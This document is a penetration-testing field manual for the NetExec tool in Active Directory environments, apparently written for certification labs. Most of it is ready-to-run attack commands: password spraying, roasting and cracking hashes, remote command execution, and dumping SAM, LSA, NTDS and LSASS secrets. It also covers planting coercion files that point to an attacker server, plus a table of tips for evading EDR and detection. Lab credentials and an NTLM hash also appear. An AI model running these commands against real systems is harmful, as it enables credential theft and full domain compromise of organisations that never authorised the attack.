---
title: "NetExec (NXC) — Active Directory & Lateral Movement Field Manual"
aliases:
  - NXC Field Manual
  - NetExec Cheat Sheet
tags:
  - cybersecurity
  - pentesting
  - netexec
  - nxc
  - active-directory
  - oscp
  - cpts
---

# NetExec (NXC) — AD & Network Field Manual
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LATERAL_HUB]]

> [!TLDR] Mission Control
> **NetExec (`nxc`)** automates discovery, authentication checks, enumeration, and exploitation across network protocols.
> 
> **FLOW:** `Ports → Protocol → Anonymous checks → Credentials → Enumerate → Privilege boundary → Validate lead → Evidence`
> 
> **PRIMARY CHECKS:** `nxc smb 172.16.5.25` → `--gen-relay-list` → `--no-bruteforce` → `--jitter` → `nxcdb`
> 
> **GOAL:** Map every host, validate every credential, dump every secret, and exploit every misconfiguration at scale. **NetExec is an automation layer, not the enumeration strategy.** Every result must answer: *What did I learn, what access does it prove, and what is the next evidence-led check?*

---

## 🎯 1. INITIAL ENUMERATION — NO CREDENTIALS

> [!CHECK] Goal: Identify live hosts, SMB configurations, and relay opportunities without needing authentication.

### Checklist
- [ ] Run basic SMB enumeration to identify OS, SMB versions, and signing status.
- [ ] Generate a relay list to identify hosts that do not require SMB signing.
- [ ] Test for anonymous/null sessions and guest access.

### Commands
```bash
# Basic Host Discovery (Hostname, OS/build, Domain, SMB dialect, Signing status)
nxc smb 172.16.5.25
nxc smb 172.16.5.0/23

# Generate Relay List (Maps network, saves ONLY hosts that don't require SMB signing)
nxc smb 172.16.5.0/23 --gen-relay-list signing-not-required.txt

# Testing anonymous logon / Null sessions
nxc smb 172.16.5.25 -u '' -p ''
nxc smb 172.16.5.25 -u 'guest' -p ''
```

> [!CHECK] Decision Branch:
> - **Null/Guest session successful?** → Proceed to Phase 2 using null session auth.
> - **Null session failed?** → Move to Phase 3 to find valid credentials via spraying or OSINT.
> - **SMB Signing disabled?** → Note the IPs from `signing-not-required.txt` for NTLM relay attacks later.

---

## 🎯 2. DOMAIN DISCOVERY & CONTEXT

> [!CHECK] Goal: Identify parent/child domains, Domain Controllers (DCs), DNS records, trusts, and hostname resolution.

### Checklist
- [ ] Enumerate domain computers and identify DCs.
- [ ] Retrieve domain SID and network information.
- [ ] Generate host mappings and Kerberos configurations for later use.

### Commands
```bash
# Enumerate computers on the target domain (Identify DCs)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --computers 
# (If null session worked in Phase 1):
nxc smb 172.16.5.25 -u '' -p '' --computers

# Get domain SID
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --get-sid

# Generate host mappings and Kerberos config (Highly valuable for exam prep)
nxc smb <target_or_cidr> --generate-hosts-file hosts.txt
nxc smb ACADEMY-EA-DC01 --generate-krb5-file krb5.conf

# DNS Options (If lab DNS is broken or specific routing is needed)
nxc smb 172.16.5.25 --dns-server 172.16.5.5 --dns-timeout 5 --dns-tcp
```

---

## 🎯 3. CREDENTIAL ACQUISITION

> [!CHECK] Goal: Obtain valid credentials through password spraying, AS-REP roasting, or exploiting exposed credentials, while strictly avoiding account lockouts.

### Checklist
- [x] Perform safe password spraying to avoid lockouts.
- [x] Roast AS-REP hashes for users without pre-authentication.
- [x] Check for exposed credentials in GPP/SYSVOL.

### Commands
```bash
# Safe Password Spraying (Tests one password per user line-by-line, avoids all-combinations)
nxc smb 172.16.5.25 -u <u_file> -p <p_file> --no-bruteforce

# Continue spraying even if a valid credential is found (with jitter to avoid lockout)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --continue-on-success --jitter 2-5

# Retrieve Kerberos 5 AS-REP etype 23 hash
nxc ldap ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -u forend -p Klmcargo2 --asreproast asreproast.out

# CRACKING COMMANDS (Hashcat)
hashcat -m 18200 asreproast.out /usr/share/wordlists/rockyou.txt --force

# Retrieves plaintext passwords pushed through Group Policy Preferences (GPP)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M gpp_password
```

---

## 🎯 4. AUTHENTICATED ENUMERATION

> [!CHECK] Goal: Map the network, users, shares, policies, and hunt for sensitive files using valid credentials.

### Checklist
- [ ] Enumerate active sessions, logged-on users, and domain users.
- [ ] Map shares, disks, and spider for sensitive files.
- [ ] Enumerate password policies, groups, and LDAP attributes.

### Commands
```bash
# --- SMB ENUMERATION ---
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --shares READ,WRITE      # Enumerate permissions on all shares
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --users                  # Enumerate domain users
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --groups                 # Enumerate domain groups
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --computers              # Enumerate domain computers
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --pass-pol               # Enumerate Password policy of the domain
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --rid-brute <MAX_RID>    # Enumerate users by bruteforcing RID (Default: 4000)

# --- LDAP ENUMERATION ---
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --active-users          # Enumerate enabled domain users only
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --groups 'Domain Admins'# Enumerate members of a specific group
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --password-not-required # Get list of users with flag PASSWD_NOTREQD
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --admin-count           # Get objects that had the value adminCount=1

# Raw LDAP Query (Targeted)
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --query '(sAMAccountName=targetuser)' 'sAMAccountName description memberOf'

# --- FILE OPERATIONS & SHARE HUNTING ---
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --get-file '\\path\\to\\remote.txt' './local.txt' # Get files
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --put-file './test.txt' '\\Windows\\Temp\\test.txt' # Put files (Test only)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL
#add -o DOWNLOAD_FLAG=True to download files
```

> [!WARNING] The "Firehose" Problem
> Dumping all attributes for all users will generate a massive amount of terminal output. 
> **Pro-Tip:** Always pipe this to a file or grep it, otherwise it will flood your screen and you'll miss the actual goodies.
> ```bash
> nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --query '(objectClass=user)' 'sAMAccountName description memberOf' > ldap-users.txt
> ```

---

## 🎯 5. PRIVILEGE ASSESSMENT

> [!CHECK] Goal: Distinguish between valid credentials, local admin, domain admin, and effective directory permissions.

### Checklist
- [ ] Check for `(Pwn3d!)` indicator (Local Admin / Command-capable access).
- [ ] Enumerate host-level checks (sessions, processes, interfaces).
- [ ] Check for delegation rights and DCSync privileges (ACLs).

### Commands
```bash
# Look for the magenta (Pwn3d!) indicator in standard SMB auth output
nxc smb 172.16.5.25 -u forend -p Klmcargo2

# Host-level checks (Requires local admin per wiki)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --loggedon-users
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --qwinsta          # Active interactive sessions
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --tasklist         # Running processes
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --interfaces       # Network interfaces

# LDAP Security Posture & Delegation
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --trusted-for-delegation  # Unconstrained delegation
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --find-delegation         # Delegation overview
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 -M laps                   # Retrieve LAPS passwords
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 --gmsa                    # Enumerate GMSA passwords
nxc ldap 172.16.5.25 -u forend -p Klmcargo2 -M daclread -o TARGET=forend ACTION=read # Read ACEs
```

---

## 🎯 6. LATERAL MOVEMENT & EXECUTION

> [!CHECK] Goal: Determine which hosts and protocols accept your identity, execute commands, and establish tunnels.

### Checklist
- [ ] Execute remote commands via SMB, WinRM, or SSH.
- [ ] Change execution methods if blocked by EDR/AMSI.
- [ ] Hunt for KeePass databases and manage RDP access.

### Commands
```bash
# --- REMOTE COMMAND EXECUTION ---
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -x <command>                 # Execute CMD (SMB)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -X <command>                 # Execute Powershell (SMB)
nxc winrm 172.16.5.25 -u forend -p Klmcargo2 -x <command>               # Execute CMD (WinRM)
nxc ssh 172.16.5.25 -u forend -p Klmcargo2 -x <command>                 # Execute via SSH (Password)

# Change Execution Method (Default: wmiexec. Options: smbexec, atexec)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -x <command> --exec-method <EXEC_METHOD>

# Local vs Domain Auth (Crucial for exam scenarios)
nxc smb 172.16.5.25 --local-auth -u '<LOCAL_USER>' -p 'Klmcargo2'

# --- KEEPASS HUNTING & EXPLOITATION ---
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M keepass_discover          # Discover if KeePass is installed
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M keepass_trigger -o ACTION=ALL KEEPASS_CONFIG_PATH=<PATH> # Trigger auto-type

# --- RDP MANAGEMENT ---
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M rdp -o ACTION=enable      # Enable RDP on the target
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M rdp -o ACTION=disable     # Disable RDP on the target (Cleanup)
nxc rdp 172.16.5.25 -u forend -p Klmcargo2 --screenshot                 # Screenshot active RDP session
```

---

## 🎯 7. DOMAIN IMPACT & SECRET DUMPING

> [!CHECK] Goal: Assess privileged access, extract secrets, coerce authentication, and validate domain compromise.

### Checklist
- [ ] Dump local secrets (SAM/LSA) and domain hashes (NTDS).
- [ ] Dump LSASS memory using evasive methods.
- [ ] Force NTLM coercion and capture hashes.
- [ ] Exploit MSSQL privileges.

### Commands
```bash
# --- EXTRACTING SECRETS ---
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --sam                # Dump Local SAM
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --lsa                # Dump Local LSA
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --ntds               # Dump NTDS.dit (drsuapi)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --ntds vss           # Dump NTDS.dit (VSS)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M lsassy            # Dump LSASS (lsassy)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M nanodump          # Dump LSASS (nanodump - evasive)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M masky             # Dump LSASS (masky - modern alternative)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M reg-query -o PATH=HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon KEY=DefaultPassword # Check AutoAdminLogon

# --- NTLM COERCION & HASH CAPTURE ---
# 1. Drop SearchConnector-ms: Drops a .searchConnector-ms file on writable shares to coerce NTLM auth
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M drop-sc -o URL=\\\\172.16.5.200\\secret SHARE=<shared_folder> FILENAME=<filename>

# 2. Slinky LNK Attack: Creates malicious .lnk files pointing to your attacker SMB server to capture NTLM hashes
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M slinky -o NAME=<LNK_filename> SERVER=172.16.5.200

# 3. Coerce Plus: Checks for multiple coerce vulnerabilities at once (PetitPotam, DFSCoerce, PrinterBug, ShadowCoerce)
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M coerce_plus -o LISTENER=172.16.5.200

# --- MSSQL ENUMERATION & EXPLOITATION ---
nxc mssql 172.16.5.25 -u forend -p Klmcargo2 -M enum_logins     # Enumerate SQL logins
nxc mssql 172.16.5.25 -u forend -p Klmcargo2 -M enum_impersonate# Check impersonation rights
nxc mssql 172.16.5.25 -u forend -p Klmcargo2 -M enum_links      # Check linked servers
nxc mssql 172.16.5.25 -u forend -p Klmcargo2 -M mssql_priv -o ACTION=privesc # MSSQL Privesc
nxc mssql 172.16.5.25 -u forend -p Klmcargo2 -x "<command>"     # MSSQL xp_cmdshell (High Impact!)
```

> [!DANGER] Impact Boundary
> Authentication and enumeration are not the same as command execution or secret dumping. Use remote execution and dumping modules **only when explicitly allowed** by the exam/ROE. They create Windows logs and artifacts.

---

## 🎯 8. DATA MANAGEMENT & CLEANUP

> [!CHECK] Goal: Track pivoted credentials, export artifacts, verify success, and clean up forensic footprints.

### Checklist
- [ ] Manage NXCDB workspaces and export credentials/shares.
- [ ] Verify downloaded files and execution logs.
- [ ] Remove uploaded binaries and rollback exploited privileges.

### Commands
```bash
# --- NXCDB MANAGEMENT ---
nxcdb                                           # Start the database shell
> workspace list                                # List workspaces
> workspace <workspace>                         # Switch workspace
> proto smb                                     # Access SMB database
> creds                                         # Display all creds
> creds plaintext                               # Display ONLY plaintext
> creds hash                                    # Display ONLY hashes
> hosts                                         # Display accessed computers
> shares                                        # Display shared folders
> export creds json /tmp/creds.json             # Export credentials (JSON preferred)
> export shares json /tmp/shares.json           # Export shares

# --- LOGGING & CLEANUP ---
# Log a specific command for evidence
nxc smb 172.16.5.25 -u forend -p Klmcargo2 --log nxc-smb.log

# Clean up Slinky LNK files after capturing the hash
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M slinky -o NAME=<LNK_filename> SERVER=172.16.5.200 CLEAN=YES

# Clean up SearchConnector-ms files
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M drop-sc -o CLEANUP=True FILENAME=<filename>

# Rollback MSSQL privileges
nxc mssql 172.16.5.25 -u forend -p Klmcargo2 -M mssql_priv -o ACTION=rollback

# Remove uploaded test tools
nxc smb 172.16.5.25 -u forend -p Klmcargo2 -x "del C:\Windows\Temp\test.txt"
```

---

## ⚡ QUICK REFERENCE TABLE

| Goal | Exact Command Syntax |
| --- | --- |
| **Anonymous Auth** | `nxc smb 172.16.5.25 -u '' -p ''` |
| **Hash Auth** | `nxc smb 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe` |
| **Local Auth** | `nxc smb 172.16.5.25 --local-auth -u forend -p Klmcargo2` |
| **Safe Spray** | `nxc smb 172.16.5.25 -u <users> -p <passs> --no-bruteforce --jitter 2-5` |
| **RID Brute** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 --rid-brute 5000` |
| **Shares Filter** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 --shares READ,WRITE` |
| **CMD Exec** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -x "whoami"` |
| **PS Exec** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -X "Get-Process"` |
| **Exec Method** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -x "whoami" --exec-method smbexec` |
| **Dump NTDS** | `nxc smb 172.16.5.5 -u forend -p Klmcargo2 --ntds vss` |
| **Dump LSASS** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M nanodump` |
| **Kerberoast** | `nxc ldap inlanefreight.local -u forend -p Klmcargo2 --kerberoasting out.txt` |
| **ASREPRoast** | `nxc ldap inlanefreight.local -u forend -p Klmcargo2 --asreproast out.txt` |
| **Coerce via LNK** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M slinky -o NAME=file.lnk SERVER=172.16.5.25` |
| **Coerce via SearchConnector** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M drop-sc -o URL=\\\\172.16.5.25\\share FILENAME=test` |
| **Clean Slinky** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M slinky -o NAME=file.lnk SERVER=172.16.5.25 CLEAN=YES` |
| **Find KeePass** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M keepass_discover` |
| **Enable RDP** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M rdp -o ACTION=enable` |
| **Check All Coerce** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 -M coerce_plus -o LISTENER=172.16.5.25` |
| **Log Command** | `nxc smb 172.16.5.25 -u forend -p Klmcargo2 --log nxc-smb.log` |

---

## 🛡️ DEFENSIVE & EVASION NOTES

| Attack Vector | Detection Signature | Mitigation / Evasion Tip |
|---|---|---|
| **Password Spraying** | Spike in Event ID 4625 (Failed) followed by 4624 (Success). | Use `--no-bruteforce` and `--jitter`. Monitor lockout policies. |
| **SMB Relay / Coercion** | Event ID 4624 (Logon Type 3) with NTLM from internal IPs. | Use `slinky`/`drop-sc` only on signing-disabled targets. Clean up with `CLEAN=YES`. |
| **LSASS Dumping** | Sysmon Event ID 10 (ProcessAccess) targeting `lsass.exe`. | Prefer `-M nanodump` or `-M masky` over `-M procdump` to evade basic EDR hooks. |
| **NTDS Extraction** | Event ID 4662 for `DS-Replication-Get-Changes` by non-DC accounts. | Use `--ntds vss` if `drsuapi` is blocked or monitored. |
| **NXC Execution** | Sysmon Event ID 1 showing `wmiexec`, `smbexec`, or `atexec` spawning `cmd.exe`. | Change `--exec-method` to `atexec` or pivot to WinRM if `wmiexec` is blocked. |

---

## 🧠 MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the network is flat."**  
> The vulnerability is **the combination of weak credentials, excessive privileges, and legacy authentication protocols that allow a single tool to automate the compromise of an entire domain.**

> [!DANGER] CME → NetExec Migration Traps
> - **Old assumption:** `cme ...` → **Correct approach:** Use `nxc ...`
> - **Old assumption:** `cmedb` → **Correct approach:** Use `nxcdb` (inspect its own `help`)
> - **Old assumption:** `Pwn3d!` always means Domain Admin → **Correct approach:** Interpret by protocol and verify privilege. It often just means Local Admin.
> - **Old assumption:** SMB signing off guarantees relay → **Correct approach:** It is only one condition in a relay path.
> - **Old assumption:** Login success means RCE → **Correct approach:** Test command capability separately and only if authorized.
> - **Old assumption:** Wiki command always matches installed release → **Correct approach:** Check local help (`nxc <protocol> --help`, `nxc <protocol> -L`, `nxc <protocol> -M <module> --options`).

> [!DONE] Final Exam Check
> 1. Enumerate targets → 2. Spray safely (`--no-bruteforce`) → 3. Hunt for `(Pwn3d!)` → 4. Harvest Hashes (`--asreproast`, `--kerberoasting`) → 5. Dump secrets (`-M nanodump`, `--ntds`) → 6. Exploit AD (`-M laps`, `--find-delegation`) → 7. Coerce (`-M slinky`, `-M drop-sc`) → 8. Export NXCDB → 9. Clean up artifacts (`CLEAN=YES`).

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LATERAL_HUB]]  ·  Manual home → [[README]]

